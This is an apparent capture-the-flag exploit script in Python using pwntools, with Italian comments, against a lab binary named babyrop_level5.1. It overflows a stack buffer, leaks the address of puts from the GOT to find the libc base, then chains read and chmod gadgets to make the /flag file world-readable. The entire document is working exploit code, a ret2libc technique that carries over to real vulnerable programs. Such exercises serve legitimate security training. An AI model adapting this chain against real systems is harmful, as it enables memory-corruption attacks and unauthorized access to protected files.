#Sampo indirizzo PUTS (programma la sta già usando -> indirizzo reale stampato già in una tab speciale-> GOT) 
# ----> per ricavarmi quello del libc <-----

from pwn import *
context.arch='amd64'
elf = ELF('/challenge/babyrop_level5.1')
io = elf.process()

padding = 0x78

###################
#TROVO INDIRIZZO PUTS#
rop = ROP(elf) # inizio la chain
rop.raw(rop.ret) #allineo stack sennò crasha
rop.puts(elf.got.puts) #scrivo con puts il suo stesso addr (tab GOT)
rop.raw(elf.symbols.challenge+5) #riavvio il programma crashato

PAYLOAD = b'A'*padding + rop.chain() #creo pl con rop.chain appena creata
io.send(PAYLOAD) #invio payload

io.recvuntil(b'Leaving!\n') #aspetto che programma finisca
puts_addr = u64(io.recv(6) + b'\x00\x00') #addr di puts = 6 byte catturati da prima + 2 byte nulli per arrivare a 8

###################
#TROVO ADDR DI LIBC SOTTRAENDO#
libc = elf.libc #facoltativo, evito di ripetere
libc.address = puts_addr - libc.symbols.puts

rop = ROP(libc) #libc perchè qui ci sono i gadget che ci servono
rop.read(0, 0x404000, 6) #leggo 6byte da stdin e li metto in 0x404000
rop.chmod(0x404000, 0o777) #cambio permessi a quello che c'è in 0x404000

###################
#INVIAMO FINALMENTE IL NUOVO PAYLAOD#

io.send(b'A'*padding + rop.chain())
io.send(b'/flag\x00') #invio flag 7b + 1b nullo per arrivare agli 8 che chiede la read
io.interactive() 